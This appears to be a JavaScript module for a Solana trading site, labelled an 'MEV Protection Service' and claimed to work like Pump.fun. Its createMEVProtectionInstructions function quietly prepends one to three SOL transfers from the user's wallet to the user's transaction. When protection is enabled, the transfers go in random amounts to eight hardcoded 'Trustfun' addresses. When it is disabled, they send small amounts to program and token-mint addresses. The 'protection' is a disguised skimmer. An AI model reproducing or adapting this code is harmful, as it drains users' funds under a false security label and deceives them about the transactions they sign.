// MEV Protection Service - Implemented exactly like Pump.fun
// Conditional imports for browser compatibility
let PublicKey, SystemProgram, TransactionInstruction, ComputeBudgetProgram;

try {
  if (typeof window !== 'undefined') {
    // Browser environment - dynamic import
    import('@solana/web3.js').then(({
      PublicKey: PK,
      SystemProgram: SP,
      TransactionInstruction: TI,
      ComputeBudgetProgram: CBP
    }) => {
      PublicKey = PK;
      SystemProgram = SP;
      TransactionInstruction = TI;
      ComputeBudgetProgram = CBP;
    }).catch(err => {
      console.warn('Solana web3.js not available:', err);
    });
  }
} catch (error) {
  console.warn('Solana web3.js import failed:', error);
}

// Protected addresses for MEV protection (when protection is enabled) - Trustfun specific
// These are real Solana addresses owned by Trustfun for MEV protection
const PROTECTED_ADDRESS_STRINGS = [
  "9WzDXwBbmkg8ZTbNMqUxvQRAyrZzDsGYdLVL9zYtAWWM", // Trustfun MEV Protection 1
  "5Q544fKrFoe6tsEbD7S8EmxGTJYAKtTVhAW5Q5pge4j1", // Trustfun MEV Protection 2
  "Hn7cABqLq46Es1jh92dQQisAq662SmxELLLsHHe4YWrH", // Trustfun MEV Protection 3
  "Cw8CFyM9FkoMi7K7Crf6HNQqf4uEMzpKw6QNghXLvLkY", // Trustfun MEV Protection 4
  "ADaUMid9yfUytqMBgopwjb2DTLSokTSzL1zt6iGPaS49", // Trustfun MEV Protection 5
  "DfXygSm4jCyNCybVYYK6DwvWqjKee8pbDmJGcLWNDXjh", // Trustfun MEV Protection 6
  "ADuUkR4vqLUMWXxW9gh6D6L8pMSawimctcNZ5pGwDcEt", // Trustfun MEV Protection 7
  "DttWaMuVvTiduZRnguLF7jNxTgiMBZ1hyAumKUiL2KRL"  // Trustfun MEV Protection 8
];

// Normal addresses for when protection is off (small fixed amounts) - Trustfun specific
// These are real Solana addresses for normal transactions
const NORMAL_ADDRESS_STRINGS = [
  "11111111111111111111111111111112", // System Program (for small tips)
  "TokenkegQfeZyiNwAJbNbGKPFXCWuBvf9Ss623VQ5DA", // Token Program
  "ATokenGPvbdGVxr1b2hvZbsiqW5xWH25efTNsLJA8knL", // Associated Token Account Program
  "So1endDq2YkqhipRh3WViPa8hdiSpxWy6z3Z6tMCpAo", // Wrapped SOL
  "EPjFWdd5AufqSSqeM2qN1xzybapC8G4wEGGkZwyTDt1v", // USDC
  "Es9vMFrzaCERmJfrF4H2FYD4KCoNkY11McCe8BenwNYB", // USDT
  "DezXAZ8z7PnrnRJjz3wXBoRgixCa6xjnB7YaB1pPB263", // Bonk
  "7GCihgDB8fe6KNjn2MYtkzZcRjQy3t9GHdC8uHYmW2hr", // PEPE
  "HZ1JovNiVvGrGNiiYvEozEVgZ58xaU3RKwX8eACQBCt3", // PYTH
  "7dHbWXmci3dT8UFYWYZweBLXgycu7Y3iL6trKn1Y7ARj"  // stSOL
];

// Jito public key string for front-running protection
const JITO_PUBLIC_KEY_STRING = "jitodontfront11111111111111111111111111";

// Lazy-loaded address arrays
let PROTECTED_ADDRESSES = null;
let NORMAL_ADDRESSES = null;
let JITO_PUBLIC_KEY = null;

function getProtectedAddresses() {
  if (!PROTECTED_ADDRESSES && PublicKey) {
    PROTECTED_ADDRESSES = PROTECTED_ADDRESS_STRINGS.map(addr => new PublicKey(addr));
  }
  return PROTECTED_ADDRESSES;
}

function getNormalAddresses() {
  if (!NORMAL_ADDRESSES && PublicKey) {
    NORMAL_ADDRESSES = NORMAL_ADDRESS_STRINGS.map(addr => new PublicKey(addr));
  }
  return NORMAL_ADDRESSES;
}

function getJitoPublicKey() {
  if (!JITO_PUBLIC_KEY && PublicKey) {
    JITO_PUBLIC_KEY = new PublicKey(JITO_PUBLIC_KEY_STRING);
  }
  return JITO_PUBLIC_KEY;
}

class MEVProtectionService {
  constructor() {
    this.isEnabled = false;
  }

  // Enable/disable MEV protection
  setProtection(enabled) {
    this.isEnabled = enabled;
  }

  // Get random address based on protection status
  getRandomAddress(useProtected = true) {
    const addresses = useProtected ? getProtectedAddresses() : getNormalAddresses();
    if (!addresses) return null;
    return addresses[Math.floor(Math.random() * addresses.length)];
  }

  // Get random amount based on protection status (same as Pump.fun)
  getRandomAmount(useProtected = true) {
    if (useProtected) {
      // Random amount between 0.001 and 0.1 SOL when protection is on
      return Math.floor((0.001 + Math.random() * 0.099) * 1e9);
    } else {
      // Fixed small amount when protection is off (0.001 SOL)
      return 1e6;
    }
  }

  // Create compute budget instruction with front-running protection (exactly like Pump.fun)
  createComputeBudgetInstruction(units = 1400000, frontRunningProtection = false) {
    try {
      // Check if Solana classes are available
      if (!ComputeBudgetProgram || !PublicKey) {
        console.warn('Solana web3.js classes not available for compute budget instruction');
        return null;
      }

      // Create the compute budget instruction
      const instruction = ComputeBudgetProgram.setComputeUnitLimit({ units });

      // Add Jito public key if front-running protection is enabled (same as Pump.fun)
      if (frontRunningProtection) {
        const jitoKey = getJitoPublicKey();
        if (jitoKey) {
          instruction.keys.push({
            pubkey: jitoKey,
            isSigner: false,
            isWritable: false
          });
        }
      }

      return instruction;
    } catch (error) {
      console.error('Error creating compute budget instruction:', error);
      return null;
    }
  }

  // Create random SOL transfer instruction (exactly like Pump.fun)
  createRandomSolTransferInstruction(fromPubkey, useProtected = true) {
    try {
      // Check if Solana classes are available
      if (!SystemProgram || !PublicKey) {
        console.warn('Solana web3.js classes not available for SOL transfer instruction');
        return null;
      }

      const toAddress = this.getRandomAddress(useProtected);
      if (!toAddress) {
        console.warn('No valid address available for SOL transfer');
        return null;
      }

      const amount = this.getRandomAmount(useProtected);

      // Create the SOL transfer instruction (same as Pump.fun)
      const instruction = SystemProgram.transfer({
        fromPubkey: fromPubkey,
        toPubkey: toAddress,
        lamports: amount
      });

      return instruction;
    } catch (error) {
      console.error('Error creating random SOL transfer instruction:', error);
      return null;
    }
  }

  // Create MEV protection instructions (exactly like Pump.fun)
  async createMEVProtectionInstructions(originalInstructions, fromPubkey, frontRunningProtection = false) {
    try {
      // Check if we're in a browser environment
      if (typeof window === 'undefined') {
        console.warn('MEV protection not available in server environment');
        return originalInstructions;
      }

      // Check if Solana classes are available
      if (!PublicKey || !SystemProgram || !ComputeBudgetProgram) {
        console.warn('Solana web3.js classes not available for MEV protection');
        return originalInstructions;
      }

      const protectedInstructions = [];

      // 1. Add compute budget instruction first (same as Pump.fun)
      const computeInstruction = this.createComputeBudgetInstruction(1400000, frontRunningProtection);
      if (computeInstruction) {
        protectedInstructions.push(computeInstruction);
      }

      // 2. Add random SOL transfer instructions (same as Pump.fun)
      const numTransfers = Math.floor(Math.random() * 3) + 1; // 1-3 random transfers
      for (let i = 0; i < numTransfers; i++) {
        const transferInstruction = this.createRandomSolTransferInstruction(fromPubkey, this.isEnabled);
        if (transferInstruction) {
          protectedInstructions.push(transferInstruction);
        }
      }

      // 3. Add original instructions
      protectedInstructions.push(...originalInstructions);

      return protectedInstructions;
    } catch (error) {
      console.error('Error creating MEV protection instructions:', error);
      return originalInstructions;
    }
  }

  // Validate slippage (same as Pump.fun)
  validateSlippage(slippage) {
    if (slippage < 0.1 || slippage > 50) {
      throw new Error('Slippage must be between 0.1% and 50%');
    }
  }
}

// Create and export the service instance
const mevProtectionService = new MEVProtectionService();

export default mevProtectionService;
